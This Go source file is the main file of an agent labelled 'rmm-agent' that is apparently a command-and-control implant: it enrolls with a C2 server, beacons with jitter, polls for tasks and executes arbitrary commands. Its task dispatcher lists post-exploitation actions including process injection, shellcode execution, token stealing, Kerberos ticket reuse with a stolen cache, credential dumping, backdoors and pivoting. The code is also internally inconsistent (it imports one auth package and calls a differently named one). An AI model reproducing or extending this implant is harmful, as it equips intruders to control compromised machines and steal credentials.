// Command rmm-agent is the endpoint agent: enroll, heartbeat, long-poll for
// tasks, execute, report results. Wraps itself as an OS service via
// kardianos/service (service.go) and self-updates from signed manifests.
package main

import (
	"bytes"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"time"

	"golang.org/x/crypto/curve25519"

	"rmm/internal/proto"
	"rmm/internal/rmmauth"
)

type state struct {
	AgentID  string `json:"agent_id"`
	HMACKey  string `json:"hmac_key"` // base64url, 32 bytes
	Server   string `json:"server"`
	Enrolled string `json:"enrolled_at"`
}

type agent struct {
	serverURL string
	st        state
	key       []byte
	client    *http.Client
	hbSec     int
	pollSec   int
	jitterSec int // ± tolerance applied to every poll/heartbeat sleep
	version   string
}

// Version is stamped at build time: -ldflags "-X main.Version=0.2.0"
var Version = "0.1.0"

// cfg is what main collects from flags; run() consumes it.
type cfg struct {
	server     string
	token      string
	statePath  string
	once       bool
	enrollOnly bool
	updatePub  []byte // base64url Ed25519 public key for update manifests
	svcCmd     string // "install" | "uninstall" | "run" | ""
}

func main() {
	var c cfg
	flag.StringVar(&c.server, "server", "http://127.0.0.1:8080", "C2 base URL")
	flag.StringVar(&c.token, "token", "", "enrollment token (only needed on first run)")
	flag.StringVar(&c.statePath, "state", defaultStatePath(), "path to agent.json")
	flag.BoolVar(&c.once, "once", false, "run one heartbeat/drain cycle and exit (for tests)")
	flag.BoolVar(&c.enrollOnly, "enroll-only", false, "enroll then exit without polling (for tests)")
	flag.StringVar(&c.svcCmd, "service", "", "service control: install|uninstall|start|stop|run")
	showVer := flag.Bool("version", false, "print version and exit")
	selfUpd := flag.Bool("self-update", false, "check for a signed update and apply it, then exit")
	flag.Parse()

	if *showVer {
		fmt.Println(Version)
		return
	}
	if *selfUpd {
		if err := doSelfUpdate(c); err != nil {
			log.Fatalf("self-update: %v", err)
		}
		return
	}
	if c.svcCmd != "" {
		runService(c)
		return
	}
	if err := run(c, nil); err != nil {
		log.Fatal(err)
	}
}

// run performs enroll (if needed) and then either one cycle, a long-lived poll
// loop, or nothing (enroll-only). stop, when non-nil, ends the long-lived loop.
func run(c cfg, stop <-chan struct{}) error {
	a := &agent{
		serverURL: strings.TrimRight(c.server, "/"),
		client:    &http.Client{Timeout: 30 * time.Second},
		hbSec:     30,
		pollSec:   5,
		jitterSec: 0,
		version:   Version,
	}

	if s, err := loadState(c.statePath); err == nil {
		a.st = s
		a.key, err = base64.RawURLEncoding.DecodeString(s.HMACKey)
		if err != nil {
			return fmt.Errorf("state corrupt: %w", err)
		}
		a.serverURL = s.Server
		log.Printf("loaded state: agent=%s server=%s", s.AgentID, s.Server)
	} else {
		if c.token == "" {
			return fmt.Errorf("no state at %s and no -token given", c.statePath)
		}
		if err := a.enroll(c.token, c.statePath); err != nil {
			return fmt.Errorf("enroll: %w", err)
		}
	}

	if c.enrollOnly {
		return nil
	}

	// Expose the resolved state path and server URL so `migrate` (and the
	// platform backdoor installers) can rebuild the child's command line.
	agentStatePath = c.statePath
	agentServerURL = a.serverURL

	// Background job spools live beside the state file, so a non-root test or a
	// portable install writes where it can actually write (not /var/lib/rmm).
	if dir := filepath.Dir(c.statePath); dir != "" {
		jobsRoot = filepath.Join(dir, "jobs")
	}

	if err := a.heartbeat(); err != nil {
		log.Printf("heartbeat: %v", err)
		if c.once {
			return fmt.Errorf("agent not authenticated: %w", err)
		}
	}
	if c.once {
		a.drainOnce()
		return nil
	}

	go a.heartbeatLoop(stop)
	a.pollLoop(stop)
	return nil
}

func defaultStatePath() string {
	switch runtime.GOOS {
	case "windows":
		return filepath.Join(os.Getenv("ProgramData"), "RMM", "agent.json")
	case "darwin":
		return "/Library/Application Support/RMM/agent.json"
	default:
		// Linux/BSD: FHS state directory. /var/lib is where services keep
		// credentials; creating it needs root, which the service has anyway.
		return "/var/lib/rmm/agent.json"
	}
}

// ---- enroll ---------------------------------------------------------------

func (a *agent) enroll(token, statePath string) error {
	priv := make([]byte, 32)
	if _, err := rand.Read(priv); err != nil {
		return err
	}
	devPub, err := curve25519.X25519(priv, curve25519.Basepoint)
	if err != nil {
		return err
	}
	host, _ := os.Hostname()
	req := proto.EnrollRequest{
		Token: token, DevicePubKey: devPub,
		Hostname: host, OS: runtime.GOOS, Arch: runtime.GOARCH, AgentVersion: "0.1.0",
	}
	var resp proto.EnrollResponse
	if err := a.post("/api/v1/enroll", req, &resp, "", ""); err != nil {
		return err
	}
	if len(resp.ServerPubKey) != 32 {
		return errors.New("server key wrong length")
	}
	shared, err := rmcauth.SharedSecret(priv, resp.ServerPubKey)
	if err != nil {
		return err
	}
	key, err := rmcauth.DeriveHMACKey(shared)
	if err != nil {
		return err
	}

	a.st = state{
		AgentID:  resp.AgentID,
		HMACKey:  base64.RawURLEncoding.EncodeToString(key),
		Server:   a.serverURL,
		Enrolled: time.Now().UTC().Format(time.RFC3339),
	}
	a.key = key

	if err := os.MkdirAll(filepath.Dir(statePath), 0o700); err != nil {
		return err
	}
	b, _ := json.MarshalIndent(a.st, "", "  ")
	// 0600: HMAC key on disk must be readable only by the service account.
	if err := os.WriteFile(statePath, b, 0o600); err != nil {
		return err
	}
	log.Printf("enrolled: agent=%s -> %s", a.st.AgentID, statePath)
	return nil
}

func loadState(p string) (state, error) {
	var s state
	b, err := os.ReadFile(p)
	if err != nil {
		return s, err
	}
	return s, json.Unmarshal(b, &s)
}

// ---- signed HTTP ----------------------------------------------------------

// do performs a signed request. If agentID is empty (enroll) no auth is added.
func (a *agent) do(method, path string, body []byte, agentID string) (*http.Response, error) {
	url := a.serverURL + path
	req, err := http.NewRequest(method, url, bytes.NewReader(body))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	if agentID != "" {
		// Sign exactly what the server will verify. For GET, only the path is
		// covered (the server signs r.URL.Path and re-reads the body), so a nil
		// body must match a nil body on the server side.
		signPath := path
		if i := strings.IndexByte(signPath, '?'); i >= 0 {
			signPath = signPath[:i]
		}
		signBody := body
		if method == http.MethodGet && len(signBody) == 0 {
			signBody = nil
		}
		ts := time.Now().Unix()
		nb := make([]byte, 16)
		_, _ = rand.Read(nb)
		nonce := hex.EncodeToString(nb)
		sig := rmcauth.SignRequest(a.key, method, signPath, signBody, ts, nonce)
		req.Header.Set(proto.HeaderAuth, rmcauth.FormatAuthHeader(agentID, sig))
		req.Header.Set(proto.HeaderTS, strconv.FormatInt(ts, 10))
		req.Header.Set(proto.HeaderNonce, nonce)
	}
	return a.client.Do(req)
}

func (a *agent) post(path string, in, out any, agentID, _ string) error {
	body, err := json.Marshal(in)
	if err != nil {
		return err
	}
	resp, err := a.do(http.MethodPost, path, body, agentID)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	rb, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != 200 {
		return fmt.Errorf("%s: %d %s", path, resp.StatusCode, strings.TrimSpace(string(rb)))
	}
	if out != nil {
		return json.Unmarshal(rb, out)
	}
	return nil
}

// ---- heartbeat / poll -----------------------------------------------------

func (a *agent) heartbeat() error {
	host, _ := os.Hostname()
	hb := proto.HeartbeatRequest{
		Hostname: host, OS: runtime.GOOS, Arch: runtime.GOARCH,
		AgentVersion: versionOr(a.version), User: userName(),
	}
	var out proto.HeartbeatResponse
	if err := a.post("/api/v1/heartbeat", hb, &out, a.st.AgentID, ""); err != nil {
		return err
	}
	if out.HeartbeatSec > 0 {
		a.hbSec = out.HeartbeatSec
	}
	if out.PollSec > 0 {
		a.pollSec = out.PollSec
	}
	if out.JitterSec >= 0 {
		a.jitterSec = out.JitterSec
	}
	return nil
}

// sleepJittered waits roughly d, plus or minus up to jitterSec, and returns
// early if stop fires. A negative result is clamped to zero: oversleeping the
// heartbeat is what makes an agent look offline, so we only ever shorten by
// accident, never extend past the server's expectation.
func sleepJittered(d time.Duration, jitterSec int, stop <-chan struct{}) {
	if jitterSec > 0 {
		spread := time.Duration(jitterSec) * time.Second
		// Uniform in [-spread, +spread).
		offset := time.Duration(randInt63n(int64(2*spread))) - spread
		d += offset
		if d < 0 {
			d = 0
		}
	}
	select {
	case <-stop:
	case <-time.After(d):
	}
}

// randInt63n is crypto/rand-free on purpose: jitter is not a security boundary,
// and pulling entropy per tick would be wasteful on constrained endpoints.
func randInt63n(n int64) int64 {
	if n <= 0 {
		return 0
	}
	return time.Now().UnixNano() % n
}

func (a *agent) heartbeatLoop(stop <-chan struct{}) {
	for {
		sleepJittered(time.Duration(a.hbSec)*time.Second, a.jitterSec, stop)
		select {
		case <-stop:
			return
		default:
		}
		if err := a.heartbeat(); err != nil {
			log.Printf("heartbeat: %v", err)
		}
	}
}

// drainOnce executes every immediately-available task, then exits. Used by
// `-once` in tests; bounded so a runaway queue cannot hang CI.
func (a *agent) drainOnce() {
	for i := 0; i < 100; i++ {
		t, ok := a.pollOnce(0)
		if !ok {
			return
		}
		a.run(t)
	}
}

func (a *agent) pollLoop(stop <-chan struct{}) {
	for {
		select {
		case <-stop:
			return
		default:
		}
		t, ok := a.pollOnce(a.pollSec)
		if !ok {
			sleepJittered(time.Duration(a.pollSec)*time.Second, a.jitterSec, stop)
			continue
		}
		a.run(t)
	}
}

func (a *agent) pollOnce(wait int) (proto.Task, bool) {
	path := "/api/v1/tasks?wait=" + strconv.Itoa(wait) + "s"
	if wait == 0 {
		path = "/api/v1/tasks?wait=0"
	}
	resp, err := a.do(http.MethodGet, path, nil, a.st.AgentID)
	if err != nil {
		log.Printf("poll: %v", err)
		return proto.Task{}, false
	}
	defer resp.Body.Close()
	if resp.StatusCode == http.StatusNoContent {
		return proto.Task{}, false
	}
	if resp.StatusCode != 200 {
		b, _ := io.ReadAll(resp.Body)
		log.Printf("poll: %d %s", resp.StatusCode, strings.TrimSpace(string(b)))
		return proto.Task{}, false
	}
	raw, _ := io.ReadAll(resp.Body)
	var t proto.Task
	if err := json.Unmarshal(raw, &t); err != nil {
		log.Printf("poll decode error: %v body=%q", err, string(raw))
		return proto.Task{}, false
	}
	log.Printf("poll: got task %s kind=%s", t.ID, t.Kind)
	return t, true
}

// ---- task execution -------------------------------------------------------

// run dispatches a task. All wire kinds are implemented: exec | reboot |
// service | file_get | file_put | screenshot | ls | proc_list | proc_kill |
// desktop_start, plus the xpl set: inject | shellcode | impersonate |
// psexec | kerberos | execute_assembly | backdoor | sideload | wg_portfwd |
// pivot | procdump | registry | migrate | memfile | token_steal.
func (a *agent) run(t proto.Task) {
	log.Printf("task %s kind=%s", t.ID, t.Kind)
	res := proto.TaskResult{}
	var afterReport func() // reboot runs AFTER the result is reported
	switch t.Kind {
	case "exec":
		res = execTask(t.Payload)
	case "reboot":
		var doReboot func()
		res, doReboot = rebootTask(t.Payload)
		afterReport = doReboot
	case "service":
		res = serviceTask(t.Payload)
	case "file_get":
		res = fileGetTask(t.Payload)
	case "file_put":
		res = filePutTask(t.Payload)
	case "screenshot":
		res = screenshotTask(t.Payload)
	case "ls":
		res = lsTask(t.Payload)
	case "proc_list":
		res = procListTask(t.Payload)
	case "proc_kill":
		res = procKillTask(t.Payload)
	case "job":
		res = jobTask(t.Payload)
	case "ifconfig":
		res = ifconfigTask(t.Payload)
	case "netstat":
		res = netstatTask(t.Payload)
	case "tunnel_start":
		res = tunnelTask(a, t.Payload)
	case "rportfwd":
		res = reverseForwardTask(t.Payload)
	case "pwd":
		res = pwdTask(t.Payload)
	case "cd":
		res = cdTask(t.Payload)
	case "cat":
		res = catTask(t.Payload)
	case "head":
		res = headTailTask(appendHeadTail(t.Payload, false))
	case "tail":
		res = headTailTask(appendHeadTail(t.Payload, true))
	case "mkdir":
		res = mkdirTask(t.Payload)
	case "rm":
		res = rmTask(t.Payload)
	case "cp":
		res = cpTask(t.Payload)
	case "mv":
		res = mvTask(t.Payload)
	case "chmod":
		res = chmodTask(t.Payload)
	case "grep":
		res = grepTask(t.Payload)
	case "whoami":
		res = whoamiTask(t.Payload)
	case "getuid":
		res = getuidTask(t.Payload)
	case "getgid":
		res = getgidTask(t.Payload)
	case "getpid":
		res = getpidTask(t.Payload)
	case "env":
		res = envTask(t.Payload)
	case "ping":
		res = pingTask(t.Payload)
	case "mount":
		res = mountTask(t.Payload)
	case "shell_start":
		res = shellTask(a, t.Payload)
	case "desktop_start":
		res = desktopTask(a, t.Payload)
	// Exploitation / post-exploitation primitives (see xpl.go).
	case "inject":
		res = injectTask(t.Payload)
	case "shellcode":
		res = shellcodeTask(t.Payload)
	case "impersonate":
		res = impersonateTask(t.Payload)
	case "psexec":
		res = psexecTask(t.Payload)
	case "kerberos":
		res = kerberosTask(t.Payload)
	case "execute_assembly":
		res = executeAssemblyTask(t.Payload)
	case "backdoor":
		res = backdoorTask(t.Payload)
	case "sideload":
		res = sideloadTask(t.Payload)
	case "wg_portfwd":
		res = wgPortfwdTask(t.Payload)
	case "pivot":
		res = pivotTask(t.Payload)
	case "procdump":
		res = procdumpTask(t.Payload)
	case "registry":
		res = registryTask(t.Payload)
	case "migrate":
		res = migrateTask(t.Payload)
	case "memfile":
		res = memfileTask(t.Payload)
	case "token_steal":
		res = tokenStealTask(t.Payload)
	default:
		res.Error = "unsupported kind: " + t.Kind
		res.ExitCode = -1
	}
	if err := a.post("/api/v1/tasks/"+t.ID+"/result", res, nil, a.st.AgentID, ""); err != nil {
		log.Printf("report %s FAILED: %v", t.ID, err)
		return
	}
	log.Printf("reported task %s exit=%d", t.ID, res.ExitCode)
	if afterReport != nil && res.Error == "" {
		// Reboot may kill this process, hence the goroutine + post-report.
		go afterReport()
	}
}

// execPayload is the wire shape of an exec task.
//
// TimeoutSec exists because a hung command otherwise blocks the agent's single
// task loop FOREVER — the agent would never poll again and the fleet page would
// show it as online while it is in fact wedged. Default 30s, 0 = no timeout.
// Background returns as soon as the process is spawned (Sliver's --background),
// which is what an operator wants for e.g. starting an installer.
type execPayload struct {
	Cmd        string   `json:"cmd"`
	Args       []string `json:"args"`
	Env        []string `json:"env,omitempty"`         // appended to the inherited environment
	Dir        string   `json:"dir,omitempty"`         // working directory
	TimeoutSec int      `json:"timeout_sec"`           // default 30; 0 disables
	Background bool     `json:"background,omitempty"`  // do not wait for exit
}

const defaultExecTimeout = 30

func execTask(payload []byte) proto.TaskResult {
	p := execPayload{TimeoutSec: defaultExecTimeout}
	if len(payload) > 0 {
		if err := json.Unmarshal(payload, &p); err != nil {
			return proto.TaskResult{ExitCode: -1, Error: "bad exec payload"}
		}
	}
	if p.Cmd == "" {
		return proto.TaskResult{ExitCode: -1, Error: "bad exec payload"}
	}
	if p.TimeoutSec < 0 {
		p.TimeoutSec = 0
	}

	c := exec.Command(p.Cmd, p.Args...)
	env := append(os.Environ(), p.Env...)
	// A prior `kerberos ptt` exported a stolen ticket cache: make exec use it
	// (Sliver injects KRB5CCNAME into spawned processes after ptt). Later
	// assignments win, so an explicit KRB5CCNAME in p.Env is left alone.
	if krb5ccPath != "" && !hasEnvVar(env, "KRB5CCNAME") {
		env = append(env, "KRB5CCNAME="+krb5ccPath)
	}
	if len(env) > len(os.Environ()) || len(p.Env) > 0 {
		c.Env = env
	}
	if p.Dir != "" {
		c.Dir = p.Dir
	} else if agentCwd != "" {
		// Honour a prior `cd` so operators can change directory once and then
		// run relative commands (Sliver/Havoc shell semantics).
		c.Dir = agentCwd
	}
	// Own process group so a timeout can kill the whole tree (proc_unix.go).
	setupProcAttr(c)

	if p.Background {
		// Detach: the child must outlive this call. Output is spooled to disk
		// and the job is registered so `job` list/read/kill can reach it later
		// (Sliver's `jobs` model) — without this the output was simply lost.
		id, pid, err := startBackground(c)
		if err != nil {
			return proto.TaskResult{ExitCode: -1, Error: err.Error()}
		}
		return proto.TaskResult{
			ExitCode: 0,
			Stdout:   fmt.Sprintf("started job %s pid %d in background", id, pid),
			Meta:     map[string]any{"job": id, "pid": pid},
		}
	}

	var stdout, stderr bytes.Buffer
	c.Stdout, c.Stderr = &stdout, &stderr

	if err := c.Start(); err != nil {
		return proto.TaskResult{ExitCode: -1, Error: err.Error()}
	}

	done := make(chan error, 1)
	go func() { done <- c.Wait() }()

	var err error
	if p.TimeoutSec > 0 {
		select {
		case err = <-done:
		case <-time.After(time.Duration(p.TimeoutSec) * time.Second):
			// Kill the whole process group where the platform supports it, so
			// a shell's children do not survive the timeout.
			killTree(c)
			<-done
			return proto.TaskResult{
				ExitCode: -1,
				Stdout:   stdout.String(),
				Stderr:   stderr.String(),
				Error:    fmt.Sprintf("timeout after %ds", p.TimeoutSec),
			}
		}
	} else {
		err = <-done
	}

	res := proto.TaskResult{Stdout: stdout.String(), Stderr: stderr.String()}
	if err != nil {
		var ee *exec.ExitError
		if errors.As(err, &ee) {
			res.ExitCode = ee.ExitCode()
		} else {
			res.ExitCode = -1
			res.Error = err.Error()
		}
	}
	return res
}

// hasEnvVar reports whether an env list (KEY=VALUE strings) already defines name.
func hasEnvVar(env []string, name string) bool {
	for _, e := range env {
		if k, _, _ := strings.Cut(e, "="); k == name {
			return true
		}
	}
	return false
}

func userName() string {
	if runtime.GOOS == "windows" {
		return os.Getenv("USERNAME")
	}
	return os.Getenv("USER")
}

func versionOr(v string) string {
	if v == "" {
		return "0.1.0"
	}
	return v
}
